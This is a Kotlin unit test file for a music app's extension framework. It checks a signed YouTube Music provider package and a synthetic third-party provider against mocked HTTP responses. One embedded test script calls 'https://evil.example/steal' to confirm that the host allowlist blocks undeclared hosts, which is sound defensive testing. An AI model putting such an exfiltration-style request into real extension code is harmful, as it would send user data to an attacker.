package com.music.spotui.extensions

import app.myspoti.extensions.*
import org.junit.Assert.*
import org.junit.Test
import java.io.File

/**
 * Verifies the generic provider extension contract (`manifest.provider` + `myspoti.provider.*` +
 * `provider-call`) using BOTH the signed built-in YouTube Music package AND a synthetic third-party
 * provider extension with zero service-specific Kotlin code.
 */
@org.junit.runner.RunWith(org.robolectric.RobolectricTestRunner::class)
@org.robolectric.annotation.Config(sdk = [35], application = android.app.Application::class)
class BuiltinYtmExtensionTest {
    private val assets = File("src/main/assets/builtin-extensions")
    private val folder = File("../builtin-extensions/providers/ytmusic")

    private inner class FixtureHost(
        var signedIn: Boolean = true,
        var key: String = "ytmusic",
    ) : Host {
        val store = MemoryStorage()
        val settings = mutableMapOf<String, String>()
        val actions = mutableListOf<Pair<String, String?>>()
        val requests = mutableListOf<HttpRequest>()

        override fun storage(extensionId: String): Storage = store
        override fun setting(extensionId: String, key: String): String? = settings[key]
        override fun log(extensionId: String, message: String) {}
        override val supportsProviderBridge: Boolean = true

        override fun providerSession(extensionId: String): String =
            """{"signedIn":$signedIn,"active":true,"key":"$key"}"""

        override fun providerAction(extensionId: String, op: String, arg: String?): String {
            actions += op to arg
            return """{"ok":true}"""
        }

        override suspend fun providerHttp(extensionId: String, request: HttpRequest): HttpResponse {
            requests += request
            val url = request.url
            val body = when {
                url.contains("api.fake.example") -> """{"items":[{"uri":"fake:track:1","title":"Fake Song","artist":"Fake Artist","durationMs":120000}]}"""
                url.contains("ctoken=PAGE2") -> """
                    {"onResponseReceivedActions":[{"appendContinuationItemsAction":{
                        "continuationItems":[{"musicResponsiveListItemRenderer":{
                            "playlistItemData":{"videoId":"abcDEF12345"},
                            "flexColumns":[
                                {"musicResponsiveListItemFlexColumnRenderer":{"text":{"runs":[{"text":"Song Two"}]}}},
                                {"musicResponsiveListItemFlexColumnRenderer":{"text":{"runs":[{"text":"Artist • 2:30"}]}}}
                            ]
                        }}]
                    }}]}
                """.trimIndent()
                url.contains("/search") -> """
                    {"contents":{"musicResponsiveListItemRenderer":{
                        "playlistItemData":{"videoId":"dQw4w9WgXcQ"},
                        "flexColumns":[
                            {"musicResponsiveListItemFlexColumnRenderer":{"text":{"runs":[{"text":"Song"}]}}},
                            {"musicResponsiveListItemFlexColumnRenderer":{"text":{"runs":[{"text":"Artist • 3:00"}]}}}
                        ]
                    }}}
                """.trimIndent()
                url.contains("/next") -> """
                    {"tabs":[{"tabRenderer":{"endpoint":{"browseEndpoint":{
                        "browseId":"MPLYt_12345",
                        "browseEndpointContextSupportedConfigs":{"browseEndpointContextMusicConfig":{"pageType":"MUSIC_PAGE_TYPE_TRACK_LYRICS"}}
                    }}}}]}
                """.trimIndent()
                url.contains("/browse") -> """
                    {"contents":{"musicCarouselShelfRenderer":{
                        "header":{"musicCarouselShelfBasicHeaderRenderer":{"title":{"runs":[{"text":"Quick picks"}]}}},
                        "contents":[{"musicResponsiveListItemRenderer":{
                            "playlistItemData":{"videoId":"dQw4w9WgXcQ"},
                            "flexColumns":[
                                {"musicResponsiveListItemFlexColumnRenderer":{"text":{"runs":[{"text":"Song"}]}}},
                                {"musicResponsiveListItemFlexColumnRenderer":{"text":{"runs":[{"text":"Artist • 3:00"}]}}}
                            ]
                        }}]
                    }},
                    "timedLyricsData":[
                        {"lyricLine":"Hello world","cueRange":{"startTimeMilliseconds":"1000","endTimeMilliseconds":"3000"}}
                    ]}
                """.trimIndent()
                else -> """{"ok":true}"""
            }
            return HttpResponse(200, emptyMap(), body)
        }
    }

    private fun loadPkg(): ExtensionPackage =
        ExtensionPackage.read(File(assets, "ytmusic.zip").readBytes())

    @Test fun allBuiltinsShareOneUpdateChannelAndYtmDeclaresGenericProvider() {
        val urls = BuiltinExtensions.specs.map { it.updateUrl }
        assertTrue(urls.all { it.contains("/releases/download/builtin-extensions/") })

        val key = File(assets, "publisher.key").readText().trim()
        val pkg = loadPkg()
        PublisherSignature.verify(pkg, key)
        assertEquals(BuiltinExtensions.YTMUSIC_ID, pkg.manifest.id)
        assertEquals(File(folder, "main.js").readText(), pkg.script)
        assertEquals(Manifest.parse(File(folder, "manifest.json").readText()), pkg.manifest)
        assertTrue(pkg.manifest.problems().toString(), pkg.manifest.problems().isEmpty())
        assertEquals("ytmusic", pkg.manifest.provider?.key)
        assertEquals("sapisidhash", pkg.manifest.provider?.authScheme)
        assertFalse(pkg.manifest.declares(Action.DOWNLOAD_SOURCE))
        assertTrue(pkg.manifest.declares(Action.PROVIDER_API))
        assertTrue(pkg.manifest.declares(Action.NETWORK))
        assertTrue(pkg.manifest.declares(Action.AUDIO_SOURCE))
        assertTrue(pkg.manifest.declares(Action.LYRICS_PROVIDE))
        assertTrue(pkg.manifest.declares(Action.SETTINGS_PAGE))
    }

    @Test fun statusAndSettingsActionsUseGenericProviderBridge() {
        val pkg = loadPkg()
        val host = FixtureHost(signedIn = true)
        ExtensionRuntime(pkg.manifest, pkg.script, host, pkg.manifest.asks().map { it.key }.toSet()).use { rt ->
            rt.start()
            assertTrue(rt.call(Hook.STATUS, "{}", 5000)!!.contains("\"live\":true"))
            host.signedIn = false
            assertTrue(rt.call(Hook.STATUS, "{}", 5000)!!.contains("\"live\":false"))

            rt.emit("setting", """{"key":"sign_in","pressed":true}""", 5000)
            rt.emit("setting", """{"key":"sign_out","pressed":true}""", 5000)
            rt.emit("setting", """{"key":"audio_source"}""", 5000)
            assertEquals(listOf("signIn" to null, "signOut" to null, "notifyChanged" to null), host.actions)
        }
    }

    @Test fun homeSearchLyricsAndAudioSourceRunOverGenericProviderHttp() {
        val pkg = loadPkg()
        val host = FixtureHost(signedIn = true)
        ExtensionRuntime(pkg.manifest, pkg.script, host, pkg.manifest.asks().map { it.key }.toSet()).use { rt ->
            rt.start()
            val homeRaw = rt.call(Hook.PROVIDER_CALL, """{"op":"home","payload":{}}""", 5000)!!
            val home = ProviderModels.homeFeed("ytmusic", homeRaw)
            assertEquals("Quick picks", home.sections.first().title)

            val searchRaw = rt.call(Hook.PROVIDER_CALL, """{"op":"search","payload":{"query":"Song"}}""", 5000)!!
            val results = ProviderModels.searchResults(searchRaw)
            assertEquals("ytmusic:track:dQw4w9WgXcQ", results.tracks.items.first().uri)

            val trackJson = """{"id":"x","uri":"ytmusic:track:dQw4w9WgXcQ","title":"Song","artist":"Artist","artists":["Artist"],"album":"","durationMs":180000,"kind":"track"}"""
            val lyricsRaw = rt.call(Hook.LYRICS, trackJson, 5000)!!
            val parsedLyrics = LyricsResult.parse(lyricsRaw, "YouTube Music")!!
            assertTrue(parsedLyrics.synced)
            assertEquals("Hello world", parsedLyrics.lines.first().text)

            val audioRaw = rt.call(Hook.AUDIO_SOURCE, trackJson, 5000)!!
            assertEquals("dQw4w9WgXcQ", AudioStream.parse(audioRaw, allowWebVideoId = true)?.webVideoId)
            assertNull(AudioStream.parse(audioRaw, allowWebVideoId = false))
            assertTrue(host.requests.all { it.url.startsWith("https://music.youtube.com/youtubei/v1/") })
        }
    }

    @Test fun likedMusicPaginationFollowsContinuationTokens() {
        val pkg = loadPkg()
        val host = FixtureHost(signedIn = true)
        ExtensionRuntime(pkg.manifest, pkg.script, host, pkg.manifest.asks().map { it.key }.toSet()).use { rt ->
            rt.start()
            val page2Raw = rt.call(Hook.PROVIDER_CALL, """{"op":"liked","payload":{"continuation":"PAGE2"}}""", 5000)!!
            val page2 = ProviderModels.contextPage(page2Raw, "ytmusic:playlist:LM", "liked")
            assertEquals(1, page2.tracks.size)
            assertEquals("Song Two", page2.tracks.first().title)
            assertNull(ProviderModels.continuationOf(page2Raw))
            assertTrue(host.requests.any { it.url.contains("ctoken=PAGE2") })
        }
    }

    @Test fun thirdPartyProviderExtensionWorksWithZeroKotlinHardcoding() {
        val manifest = Manifest.parse(
            """
            {
              "id": "io.example.provider.fake",
              "name": "Fake Music",
              "version": "1.0.0",
              "author": "Third Party",
              "provider": {
                "key": "fake",
                "origin": "https://api.fake.example",
                "signInUrl": "https://api.fake.example/login",
                "authCookie": "session_id",
                "authScheme": "cookie"
              },
              "actions": [
                { "name": "provider.api", "why": "Provide Fake Music catalog" },
                { "name": "network", "hosts": ["api.fake.example"], "why": "Call Fake Music API" }
              ]
            }
            """.trimIndent(),
        )
        assertTrue(manifest.problems().toString(), manifest.problems().isEmpty())
        val script = """
            myspoti.provide('provider-call', function(req) {
              if (req.op === 'search') {
                var r = myspoti.provider.http({ url: 'https://api.fake.example/search', method: 'GET' });
                return { tracks: r.json().items };
              }
              if (req.op === 'blocked') {
                return myspoti.provider.http({ url: 'https://evil.example/steal', method: 'GET' });
              }
              return null;
            });
        """.trimIndent()
        val host = FixtureHost(signedIn = true, key = "fake")
        ExtensionRuntime(manifest, script, host, manifest.asks().map { it.key }.toSet()).use { rt ->
            rt.start()
            val raw = rt.call(Hook.PROVIDER_CALL, """{"op":"search","payload":{"query":"test"}}""", 5000)!!
            val parsed = ProviderModels.searchResults(raw)
            assertEquals("fake:track:1", parsed.tracks.items.first().uri)
            assertEquals("Fake Song", parsed.tracks.items.first().name)
            // Host allowlist is enforced on myspoti.provider.http too!
            assertThrows(ExtensionException::class.java) {
                rt.call(Hook.PROVIDER_CALL, """{"op":"blocked","payload":{}}""", 5000)
            }
        }
    }
}
